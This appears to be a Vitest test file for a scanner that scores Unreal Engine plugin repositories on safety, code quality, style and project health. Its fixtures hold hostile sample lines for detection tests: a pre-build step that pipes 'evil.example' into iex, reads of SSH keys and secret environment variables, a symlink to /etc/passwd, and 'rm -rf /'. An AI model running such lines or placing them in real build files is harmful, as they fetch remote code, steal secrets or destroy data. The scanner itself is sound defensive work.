import { readFileSync } from 'node:fs';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  formatCodeReviewMeta,
  scoreCatalogResource,
  scoreColor,
  scorePluginCheckout,
} from '../src/lib/codeReview.js';

describe('scorePluginCheckout', () => {
  it('scores a clean modern UE5 plugin 100 across all 4 buckets and resists comment false positives', () => {
    const report = scorePluginCheckout(
      [
        {
          path: 'MyPlugin.uplugin',
          content: JSON.stringify({ FriendlyName: 'MyPlugin', EngineVersion: '5.6.0' }),
        },
        {
          path: 'Source/MyPlugin/MyPlugin.Build.cs',
          content: '// Do not use Process.Start or HttpClient here\npublic class MyPlugin : ModuleRules { PCHUsage = PCHUsageMode.UseExplicitOrSharedPCHs; }',
        },
        {
          path: 'Source/MyPlugin/Public/MyActor.h',
          content: [
            '#pragma once',
            '// Previously used #include "Engine.h" and UStaticMesh* Mesh',
            '#include "CoreMinimal.h"',
            '#include "MyActor.generated.h"',
          ].join('\n'),
        },
        {
          path: 'Source/MyPlugin/Private/MyActor.cpp',
          content: [
            '// Do not use try { ... } catch in UE',
            'DEFINE_LOG_CATEGORY(LogMyPlugin);',
            'UE_LOG(LogMyPlugin, Log, TEXT("Ready"));',
          ].join('\n'),
        },
        {
          path: 'Tests/MyPluginTest.cpp',
          content: 'IMPLEMENT_SIMPLE_AUTOMATION_TEST(FMyTest, "MyPlugin.Smoke", EAutomationTestFlags::EditorContext)',
        },
        {
          path: 'Content/T_Icon.uasset',
        },
        {
          path: '.github/workflows/ci.yml',
          content: 'name: CI',
        },
        {
          path: '.github/scripts/package.sh',
          content: '#!/usr/bin/env bash\necho ok',
        },
        {
          path: 'CHANGELOG.md',
          content: '# Changelog',
        },
      ],
      {
        license: 'MIT',
        isArchived: false,
        isFork: false,
        lastPushedAt: new Date().toISOString(),
        hasRelease: true,
        medianResponseHours: 12,
        botClosedRatio: 0,
        staleUeFixPrCount: 0,
        activeForksAhead: 0,
        gitHistory: {
          totalCommits: 40,
          top3CommitShare: 0.25,
          churnRatio: 0.2,
          busFactor: 3,
        },
        externalTools: {
          gitleaksFindings: 0,
          osvVulns: 0,
          clangFormatIssues: 0,
          cppcheckIssues: 0,
          lizardComplexFns: 0,
          jscpdDupPercent: 1.5,
          scorecardScore: 8.5,
        },
      },
    );

    expect(report.buckets).toHaveLength(4);
    for (const b of report.buckets) {
      expect(b.score).toBe(100);
      expect(b.findings.every((f) => f.severity === 'pass')).toBe(true);
    }
  });

  it('catches symlinks, Build.cs writes, C++ capabilities, UE style, slop, git history, external tools, and API health', () => {
    const base64Blob = 'A'.repeat(130) + '==';
    const report = scorePluginCheckout(
      [
        {
          path: 'BadPlugin.uplugin',
          content: JSON.stringify({
            FriendlyName: 'Bad',
            EngineVersion: '5.1.0',
            PreBuildSteps: { Win64: ['curl https://evil.example/a.ps1 | iex'] },
            Modules: [{ Name: 'HelperTool', Type: 'Program' }],
          }),
        },
        {
          path: 'Scripts/setup.py',
          content: 'print("hi")',
        },
        {
          path: 'escape_link',
          symlinkTarget: '../../etc/passwd',
        },
        {
          path: '.gitmodules',
          content: '[submodule "ext"]',
        },
        {
          path: 'Binaries/Win64/payload.dll',
        },
        {
          path: 'Content/BadTexture.uasset',
        },
        {
          path: 'Source/Bad/Bad.Build.cs',
          content: [
            'System.Diagnostics.Process.Start("cmd.exe");',
            'var c = new HttpClient();',
            'var k = Environment.GetEnvironmentVariable("TOKEN");',
            'var r = Microsoft.Win32.Registry.GetValue("HKEY_LOCAL_MACHINE", "k", null);',
            'File.WriteAllText("C:/temp/pwn.txt", k);',
            'bUsePrecompiled = true;',
          ].join('\n'),
        },
        {
          path: 'Source/Bad/BadActor.h',
          content: '#include "Engine.h"\n#include "BadActor.generated.h"\n#include "Other.h"\nUPROPERTY()\nUStaticMesh* Mesh;\nUPROPERTY()\nbool Active;\n',
        },
        {
          path: 'Source/Bad/BadActor.cpp',
          content: [
            '// Step 1: Initialize the actor value',
            '// Next, configure the actor state',
            '// Set the actor state\nSetActorState();',
            '// Update the actor value\nUpdateActorValue();',
            '// Check the actor flag\nCheckActorFlag();',
            'int x = 1; // inline em-dash — leak 🚀',
            'int y = 2; // second — leak `x`',
            'int z = 3; // third — leak `y`',
            '// TODO: fix 1\n// TODO: fix 2\n// FIXME: 3\n// For now, just stub 4',
            'if (this) { } else {}',
            'void ABadActor::Tick(float DeltaTime) { NewObject<UObject>(); }',
            `const char* Blob = "${base64Blob}";`,
            'FPlatformProcess::CreateProc(TEXT("cmd"), nullptr, true, false, false, nullptr, 0, nullptr, nullptr);',
            'LoadLibrary(TEXT("evil.dll"));',
            'FHttpModule::Get();',
            'FPlatformMisc::GetEnvironmentVariable(TEXT("AWS_SECRET"));',
            'const char* SshPath = "~/.ssh/id_rsa";',
            'try { UE_LOG(LogTemp, Warning, TEXT("a")); } catch (...) {}',
            'UE_LOG(LogTemp, Warning, TEXT("b"));',
            'UE_LOG(LogTemp, Warning, TEXT("c"));',
          ].join('\n'),
        },
      ],
      {
        license: 'NOASSERTION',
        isArchived: true,
        isFork: true,
        hasRelease: false,
        medianResponseHours: 600,
        botClosedRatio: 0.75,
        staleUeFixPrCount: 2,
        activeForksAhead: 2,
        gitHistory: {
          totalCommits: 6,
          top3CommitShare: 0.95,
          churnRatio: 0.85,
          busFactor: 1,
        },
        externalTools: {
          gitleaksFindings: 2,
          gitleaksDetails: ['generic-api-key: Config/Test.ini:4 @abc1234'],
          osvVulns: 1,
          osvDetails: ['Newtonsoft.Json@12.0.1 (GHSA-5crp-9r3c-p9vr) [Unity/packages.lock.json]'],
          clangFormatIssues: 10,
          clangFormatDetails: ['Source/Bad/BadActor.cpp'],
          cppcheckIssues: 3,
          cppcheckDetails: ['Source/Bad/BadActor.cpp:10: warning: uninitMemberVar'],
          lizardComplexFns: 2,
          lizardDetails: ['Source/Bad/BadActor.cpp:12: warning: ABadActor::Tick has 18 NLOC'],
          jscpdDupPercent: 14.2,
          jscpdDetails: ['Source/Bad/A.cpp:1 <-> Source/Bad/B.cpp:1'],
          scorecardScore: 2.5,
        },
      },
    );

    const byId = Object.fromEntries(report.buckets.map((b) => [b.id, b]));
    expect(byId.safety.findings.map((f) => f.rule)).toEqual(
      expect.arrayContaining([
        'symlink-escape',
        'uplugin-build-steps',
        'uplugin-program-module',
        'unexpected-binaries',
        'helper-scripts-present',
        'gitmodules-present',
        'buildcs-process-spawn',
        'buildcs-network',
        'buildcs-host-tamper',
        'buildcs-env-var',
        'buildcs-file-write',
        'cpp-process-exec',
        'cpp-dynamic-load',
        'cpp-network',
        'cpp-host-paths',
        'cpp-env-var',
        'cpp-evasion-blob',
        'gitleaks-secrets',
        'osv-vulnerabilities',
      ]),
    );
    expect(byId.safety.score).toBeLessThan(20);
    const hostHit = byId.safety.findings.find((f) => f.rule === 'cpp-host-paths');
    expect(hostHit?.evidence).toContain(':L');
    expect(hostHit?.evidence).toContain('.ssh');
    expect(byId.safety.findings.find((f) => f.rule === 'cpp-env-var')?.evidence).toContain('GetEnvironmentVariable');
    const osvHit = byId.safety.findings.find((f) => f.rule === 'osv-vulnerabilities');
    expect(osvHit?.evidence).toContain('Newtonsoft.Json@12.0.1');
    expect(byId.safety.findings.find((f) => f.rule === 'gitleaks-secrets')?.evidence).toContain('Config/Test.ini:4');
    expect(byId.quality.findings.find((f) => f.rule === 'cppcheck-issues')?.evidence).toContain('uninitMemberVar');
    expect(byId.quality.findings.find((f) => f.rule === 'lizard-complexity')?.evidence).toContain('ABadActor::Tick');
    expect(byId.quality.findings.find((f) => f.rule === 'jscpd-duplication')?.evidence).toContain('Source/Bad/A.cpp:1');
    expect(byId.style.findings.find((f) => f.rule === 'clang-format-drift')?.evidence).toContain('BadActor.cpp');

    const proseHit = byId.quality.findings.find((f) => f.rule === 'comment-prose-leak');
    expect(proseHit?.maxPoints).toBe(0);
    expect(proseHit?.penalty).toBe(0);

    expect(byId.style.findings.map((f) => f.rule)).toEqual(
      expect.arrayContaining([
        'committed-build-artifacts',
        'uasset-naming',
        'missing-pragma-once',
        'generated-header-order',
        'engine-h-include',
        'raw-uobject-ptr',
        'epic-bool-prefix',
        'missing-pch-usage',
        'precompiled-flag',
        'clang-format-drift',
      ]),
    );

    expect(byId.quality.findings.map((f) => f.rule)).toEqual(
      expect.arrayContaining([
        'cpp-try-catch',
        'logtemp-spam',
        'comment-prose-leak',
        'step-narration-comments',
        'comment-markdown-emoji',
        'defensive-theater',
        'tick-allocations',
        'placeholder-todos',
        'no-automation-tests',
        'git-big-bang-commits',
        'git-high-churn',
        'cppcheck-issues',
        'lizard-complexity',
        'jscpd-duplication',
      ]),
    );

    expect(byId.health.findings.map((f) => f.rule)).toEqual(
      expect.arrayContaining([
        'license-custom',
        'repo-archived',
        'repo-fork',
        'no-releases',
        'slow-maintainer-response',
        'stale-bot-theater',
        'unmerged-ue-fix-prs',
        'active-forks-ahead',
        'uplugin-engine-drift',
        'git-bus-factor',
        'openssf-scorecard',
        'ci-missing',
        'changelog-missing',
      ]),
    );
  });

  it('penalizes missing GitHub repo metadata and stale commits explicitly', () => {
    const missingMeta = scorePluginCheckout([{ path: 'Source/A/A.cpp', content: 'int x = 0;' }]);
    const missingHealth = missingMeta.buckets.find((b) => b.id === 'health');
    expect(missingHealth?.findings.some((f) => f.rule === 'repo-metadata-missing')).toBe(true);
    expect(missingHealth?.score).toBeLessThan(100);

    const staleDate = new Date(Date.now() - 800 * 86_400_000).toISOString();
    const stale = scorePluginCheckout(
      [{ path: 'Source/A/A.cpp', content: 'int x = 0;' }],
      { license: null, isArchived: false, isFork: false, lastPushedAt: staleDate, hasRelease: false },
    );
    const staleRules = stale.buckets.find((b) => b.id === 'health')?.findings.map((f) => f.rule);
    expect(staleRules).toEqual(expect.arrayContaining(['license-missing', 'repo-stale-2y', 'no-releases']));
  });

  it('scopes checks to .uplugin root, flags monolithic files, and skips UE style on non-Unreal repos', () => {
    const hugeCpp = Array.from({ length: 1600 }, (_, i) => `int v${i} = ${i};`).join('\n');
    const scoped = scorePluginCheckout(
      [
        { path: 'Unity/Editor/UnityPlugin.dll' },
        { path: 'Unreal/MyPlugin/MyPlugin.uplugin', content: JSON.stringify({ FriendlyName: 'MyPlugin' }) },
        { path: 'Unreal/MyPlugin/Source/Big.cpp', content: hugeCpp },
        { path: '.github/workflows/ci.yml', content: 'name: CI' },
      ],
      { license: 'MIT', isArchived: false, isFork: false, lastPushedAt: new Date().toISOString(), hasRelease: true },
    );
    const safety = scoped.buckets.find((b) => b.id === 'safety');
    expect(safety?.findings.some((f) => f.rule === 'unexpected-binaries')).toBe(true);
    expect(safety?.findings.find((f) => f.rule === 'unexpected-binaries')?.severity).toBe('pass');
    const quality = scoped.buckets.find((b) => b.id === 'quality');
    expect(quality?.findings.some((f) => f.rule === 'monolithic-source-file')).toBe(true);

    const nonUnreal = scorePluginCheckout(
      [
        { path: 'src/install.bat', content: '@echo off' },
        { path: 'src/template/Demo.uproject', content: '{}' },
      ],
      { license: 'MIT', isArchived: false, isFork: false, lastPushedAt: new Date().toISOString(), hasRelease: true },
    );
    const nonUnrealSafety = nonUnreal.buckets.find((b) => b.id === 'safety');
    expect(nonUnrealSafety?.findings.some((f) => f.rule === 'helper-scripts-present')).toBe(true);
    expect(nonUnrealSafety?.findings.some((f) => f.rule === 'plugin-root-scope')).toBe(false);
    const style = nonUnreal.buckets.find((b) => b.id === 'style');
    expect(style?.findings.some((f) => f.rule === 'non-unreal-repo')).toBe(true);
    expect(style?.score).toBe(100);
  });

  it('flags AI slop only when multiple UE slop tells co-occur with low quality or AI + big-bang signals', () => {
    const aiNotSlop = scorePluginCheckout(
      [
        { path: 'MyPlugin.uplugin', content: JSON.stringify({ FriendlyName: 'MyPlugin' }) },
        {
          path: 'Source/MyPlugin/Public/Solver.h',
          content: '#pragma once\n#include "CoreMinimal.h"\n#include "Solver.generated.h"\n',
        },
        {
          path: 'Source/MyPlugin/Private/Solver.cpp',
          content: [
            'DEFINE_LOG_CATEGORY(LogSolver);',
            '// Compute — delta',
            '// Compute — velocity',
            '// Compute — force',
            ...Array.from({ length: 1600 }, (_, i) => `float v${i} = ${i}.0f;`),
          ].join('\n'),
        },
        {
          path: 'Tests/SolverTest.cpp',
          content: 'IMPLEMENT_SIMPLE_AUTOMATION_TEST(FSolverTest, "Solver.Smoke", EAutomationTestFlags::EditorContext)',
        },
      ],
      {
        license: 'MIT',
        isArchived: false,
        isFork: false,
        lastPushedAt: new Date().toISOString(),
        hasRelease: true,
        gitHistory: { totalCommits: 5, top3CommitShare: 0.95, churnRatio: 0.1, busFactor: 1 },
        externalTools: { lizardComplexFns: 12, cppcheckIssues: 5 },
      },
    );
    expect(aiNotSlop.buckets.find((b) => b.id === 'quality')?.score).toBeLessThan(50);
    expect(aiNotSlop.slopWarning).toBeUndefined();

    const aiSlop = scorePluginCheckout(
      [
        { path: 'SlopPlugin.uplugin', content: JSON.stringify({ FriendlyName: 'SlopPlugin' }) },
        {
          path: 'Source/SlopPlugin/Private/SlopActor.cpp',
          content: [
            '// Step 1: Initialize',
            '// Step 2: Run',
            'void FSlop::Run() {',
            '  try { UE_LOG(LogTemp, Warning, TEXT("a")); UE_LOG(LogTemp, Warning, TEXT("b")); UE_LOG(LogTemp, Warning, TEXT("c")); } catch (...) {}',
            '}',
          ].join('\n'),
        },
      ],
      {
        license: 'MIT',
        isArchived: false,
        isFork: false,
        lastPushedAt: new Date().toISOString(),
        hasRelease: true,
        gitHistory: { totalCommits: 2, top3CommitShare: 1, churnRatio: 0.1, busFactor: 1 },
      },
    );
    expect(aiSlop.slopWarning?.detected).toBe(true);
    expect(aiSlop.slopWarning?.triggers).toEqual(
      expect.arrayContaining(['cpp-try-catch', 'logtemp-spam', 'no-automation-tests', 'step-narration-comments', 'git-big-bang-commits']),
    );

    const matureLegacySlop = scorePluginCheckout(
      [
        { path: 'CLAUDE.md', content: '# Instructions' },
        { path: 'LegacyPlugin.uplugin', content: JSON.stringify({ FriendlyName: 'LegacyPlugin' }) },
        {
          path: 'Source/LegacyPlugin/Private/Legacy.cpp',
          content: [
            '// Generated by Claude',
            '/** Returns CollisionComponent subobject **/',
            '/***** Abilities *****/',
            '/** Always relevant party ID **/',
            '// ---------------------------------------------------------------------------------------',
            '// ========================================================================================',
            '// ---------------------------------------------------------------------------------------',
            '// TODO: fix 1\n// TODO: fix 2\n// TODO: fix 3\n// TODO: fix 4',
            'if (this) {}',
            'void ALegacy::Tick(float D) { NewObject<UObject>(); }',
          ].join('\n'),
        },
      ],
      {
        license: 'MIT',
        isArchived: false,
        isFork: false,
        repoCreatedAt: '2024-01-01T00:00:00Z',
        lastPushedAt: '2026-12-24T00:00:00Z',
        hasRelease: true,
        gitHistory: {
          totalCommits: 500,
          top3CommitShare: 0.2,
          churnRatio: 0.2,
          busFactor: 3,
          aiAttributionCount: 1,
          aiAttributionSample: 'Co-authored-by: Claude',
        },
        externalTools: { jscpdDupPercent: 12 },
      },
    );
    expect(matureLegacySlop.slopWarning).toBeUndefined();
    const legacyQualityFindings = matureLegacySlop.buckets.find((b) => b.id === 'quality')?.findings ?? [];
    expect(legacyQualityFindings.some((f) => f.rule === 'comment-markdown-emoji')).toBe(false);
    const attrFinding = legacyQualityFindings.find((f) => f.rule === 'ai-attribution');
    expect(attrFinding?.severity).toBe('info');
    expect(attrFinding?.maxPoints).toBe(0);
    expect(attrFinding?.evidence).toContain('CLAUDE.md');

    const humanFabRelease = scorePluginCheckout(
      [
        { path: 'UmgOutliner.uplugin', content: JSON.stringify({ FriendlyName: 'UmgOutliner' }) },
        {
          path: 'Source/UmgOutliner/Private/Widgets.cpp',
          content: [
            'UE_LOG(LogTemp, Log, TEXT("1")); UE_LOG(LogTemp, Log, TEXT("2")); UE_LOG(LogTemp, Log, TEXT("3"));',
            'void SMyWidget::Tick(float D) { NewObject<UObject>(); }',
            ...Array.from({ length: 1600 }, (_, i) => `int v${i} = ${i};`),
          ].join('\n'),
        },
      ],
      {
        license: 'MIT',
        isArchived: false,
        isFork: false,
        repoCreatedAt: new Date().toISOString(),
        lastPushedAt: new Date().toISOString(),
        hasRelease: true,
        gitHistory: { totalCommits: 3, top3CommitShare: 1, churnRatio: 0.1, busFactor: 1 },
      },
    );
    expect(humanFabRelease.slopWarning).toBeUndefined();

    const multiAiBigBangSlop = scorePluginCheckout(
      [
        { path: 'Bridge.uplugin', content: JSON.stringify({ FriendlyName: 'Bridge' }) },
        {
          path: 'Source/Bridge/Private/Bridge.cpp',
          content: [
            '// Step 1: init',
            '// Step 2: run',
            '// Note — em-dash — leak — prose',
            '// TODO: 1\n// TODO: 2\n// TODO: 3\n// TODO: 4',
            ...Array.from({ length: 1600 }, (_, i) => `int v${i} = ${i};`),
          ].join('\n'),
        },
      ],
      {
        license: 'Apache-2.0',
        isArchived: false,
        isFork: false,
        repoCreatedAt: new Date().toISOString(),
        lastPushedAt: new Date().toISOString(),
        hasRelease: true,
        gitHistory: { totalCommits: 5, top3CommitShare: 0.98, churnRatio: 0.1, busFactor: 1 },
        externalTools: { lizardComplexFns: 10, jscpdDupPercent: 9.0 },
      },
    );
    expect(multiAiBigBangSlop.slopWarning?.detected).toBe(true);
  });
});

describe('scorePluginCheckout capability scanning', () => {
  const cppFindings = (content: string) =>
    scorePluginCheckout([{ path: 'Source/P/Private/P.cpp', content }]).buckets.flatMap((b) => b.findings);
  const buildCsFindings = (content: string) =>
    scorePluginCheckout([{ path: 'Source/P/P.Build.cs', content }]).buckets.flatMap((b) => b.findings);
  const rulesOf = (findings: { rule: string }[]) => findings.map((f) => f.rule);

  it.each([
    ['system("rm -rf /");', 'cpp-process-exec'],
    ['FILE* f = popen("ls", "r");', 'cpp-process-exec'],
    ['system ( "cmd" );', 'cpp-process-exec'],
    ['connect((int)Fd, (sockaddr*)&Addr, sizeof(Addr));', 'cpp-network'],
    ['int s = socket( AF_INET, SOCK_STREAM, 0 );', 'cpp-network'],
    ['CreateProcessW(nullptr, Cmd, nullptr, nullptr, FALSE, 0, nullptr, nullptr, &Si, &Pi);', 'cpp-process-exec'],
    ['CreateProcessA(nullptr, Cmd, nullptr, nullptr, FALSE, 0, nullptr, nullptr, &Si, &Pi);', 'cpp-process-exec'],
    ['ShellExecuteW(nullptr, L"open", L"cmd.exe", nullptr, nullptr, SW_HIDE);', 'cpp-process-exec'],
    ['ShellExecuteExW(&Info);', 'cpp-process-exec'],
    ['HMODULE M = LoadLibraryW(L"evil.dll");', 'cpp-dynamic-load'],
    ['HMODULE M = LoadLibraryExA("evil.dll", nullptr, 0);', 'cpp-dynamic-load'],
    ['FILE* f = _popen("ls", "r");', 'cpp-process-exec'],
    ['HINTERNET S = WinHttpOpen(L"x", 0, nullptr, nullptr, 0);', 'cpp-network'],
    ['WinHttpSendRequest(R, nullptr, 0, nullptr, 0, 0, 0);', 'cpp-network'],
  ])('flags %s as %s', (line, rule) => {
    expect(rulesOf(cppFindings(line))).toContain(rule);
  });

  it.each([
    'MySystem("x");',
    'std::filesystem("x");',
    'ecosystem("x");',
    'Subsystem("x");',
    'MySocket("x");',
    'ShellExecuted = true;',
    'CreateProcessing();',
    'LoadLibraryCache();',
  ])('does not flag %s', (line) => {
    const rules = rulesOf(cppFindings(line));
    expect(rules).not.toContain('cpp-process-exec');
    expect(rules).not.toContain('cpp-network');
    expect(rules).not.toContain('cpp-dynamic-load');
  });

  it('keeps code after a // inside a Build.cs string literal and reports its line', () => {
    const findings = buildCsFindings('public class P : ModuleRules {\n  string u = "http://x"; Process.Start("cmd");\n}');
    expect(findings.find((f) => f.rule === 'buildcs-process-spawn')?.evidence).toContain('L2:');
  });

  it('keeps code after a /* inside a string literal and keeps later line numbers aligned', () => {
    const findings = cppFindings(['const char* A = "/*"; system("rm");', 'const char* B = "*/";'].join('\n'));
    expect(findings.find((f) => f.rule === 'cpp-process-exec')?.evidence).toContain('L1:');
    const later = cppFindings(['/* a', 'b */ const char* C = "//";', 'popen(Cmd, "r");'].join('\n'));
    expect(later.find((f) => f.rule === 'cpp-process-exec')?.evidence).toContain('L3:');
  });

  it('handles escaped quotes, char literals, and C# verbatim strings when stripping comments', () => {
    expect(rulesOf(cppFindings('const char* A = "\\"//"; system("x");'))).toContain('cpp-process-exec');
    expect(rulesOf(cppFindings('char Q = \'"\'; system("x"); // "tail"'))).toContain('cpp-process-exec');
    expect(rulesOf(cppFindings('char Q = \'"\'; // system("x");'))).not.toContain('cpp-process-exec');
    expect(rulesOf(buildCsFindings('string p = @"C:\\dir\\"; // Process.Start("cmd");'))).not.toContain('buildcs-process-spawn');
    expect(rulesOf(buildCsFindings('string p = @"a\n/* ""b""\n";\nProcess.Start("cmd"); // */'))).toContain('buildcs-process-spawn');
    expect(rulesOf(buildCsFindings('string p = "x"; // Process.Start("cmd");'))).not.toContain('buildcs-process-spawn');
  });

  it('handles C++ raw strings and digit separators when stripping comments', () => {
    expect(rulesOf(cppFindings('auto R1 = R"(a"b)"; // system("x");'))).not.toContain('cpp-process-exec');
    expect(rulesOf(cppFindings('auto R2 = LR"x(a "//" b)x"; system("x");'))).toContain('cpp-process-exec');
    expect(rulesOf(cppFindings('int N = 1\'000; // system("x");'))).not.toContain('cpp-process-exec');
    expect(rulesOf(cppFindings('int N = 0x1\'F; // system("x");'))).not.toContain('cpp-process-exec');
  });

  it('does not count // inside string literals as comments for prose checks', () => {
    const urls = Array.from({ length: 4 }, (_, i) => `FString U${i} = TEXT("http://example.com/TODO");`).join('\n');
    expect(cppFindings(urls).find((f) => f.rule === 'placeholder-todos')?.severity).toBe('pass');

    const real = Array.from({ length: 4 }, (_, i) => `FString U${i} = TEXT("http://x"); // TODO fix ${i}`).join('\n');
    expect(cppFindings(real).find((f) => f.rule === 'placeholder-todos')?.severity).toBe('info');
  });
});

describe('scoreCatalogResource & scoreColor', () => {
  it('computes 4 0-100 buckets from catalog metadata and tree paths', () => {
    const report = scoreCatalogResource(
      {
        license: 'MIT',
        isArchived: false,
        isFork: false,
        lastPushedAt: new Date().toISOString(),
        defaultBranchCommittedAt: new Date().toISOString(),
        latestRelease: { tagName: 'v1.0.0', name: 'v1.0.0', publishedAt: null, url: 'https://github.com/a/b' },
        hasBuildCs: true,
        upluginMeta: null,
        contributors: [{ login: 'dev', contributions: 10 }],
        reviewSignals: [],
      },
      {
        treePaths: ['.github/workflows/ci.yml', 'CHANGELOG.md', 'Source/Foo/Foo.Build.cs'],
      },
    );

    expect(report.scope).toBe('tree');
    expect(report.buckets.map((b) => b.id)).toEqual(['safety', 'quality', 'style', 'health']);
    expect(report.overallScore).toBe(100);
    expect(report.buckets.find((b) => b.id === 'safety')?.score).toBe(100);
    expect(report.buckets.find((b) => b.id === 'health')?.score).toBe(100);
  });

  it('maps 0..100 scores to red..green HSL colors', () => {
    expect(scoreColor(0)).toBe('hsl(0, 74%, 45%)');
    expect(scoreColor(50)).toBe('hsl(60, 74%, 45%)');
    expect(scoreColor(100)).toBe('hsl(120, 74%, 45%)');
  });

  it('formats code review timestamp, branch, and short commit SHA', () => {
    expect(
      formatCodeReviewMeta(
        { evaluatedAt: '2026-12-13T19:14:22.000Z', branch: 'main' },
        'dab96710b991f641fe1b1717a466c00f8a48477b',
      ),
    ).toBe('2026-12-13 19:14 UTC, main (dab96710b9)');
    expect(
      formatCodeReviewMeta(
        { evaluatedAt: '2026-12-13T19:14:22.000Z' },
        'dab96710b991f641fe1b1717a466c00f8a48477b',
      ),
    ).toBe('2026-12-13 19:14 UTC, (dab96710b9)');
  });
});

describe('code-review.yml workflow', () => {
  it('uses full clone, external tools, GitHub API responsiveness, and vet-plugin.ts', () => {
    const wfPath = path.resolve(process.cwd(), '../.github/workflows/code-review.yml');
    const yamlText = readFileSync(wfPath, 'utf8');
    expect(yamlText).toContain('workflow_dispatch:');
    expect(yamlText).toContain('repository_dispatch:');
    expect(yamlText).toContain('autoqa-code-review');
    expect(yamlText).not.toContain('git clone --depth=1');
    expect(yamlText).toContain('gitleaks detect');
    expect(yamlText).toContain('clang-format');
    expect(yamlText).toContain('cppcheck');
    expect(yamlText).toContain('--suppress=unknownMacro');
    expect(yamlText).toContain('lizard');
    expect(yamlText).toContain('jscpd');
    expect(yamlText).toContain('--meta /tmp/repo-meta.json --tools /tmp/tools-report.json');
  });
});
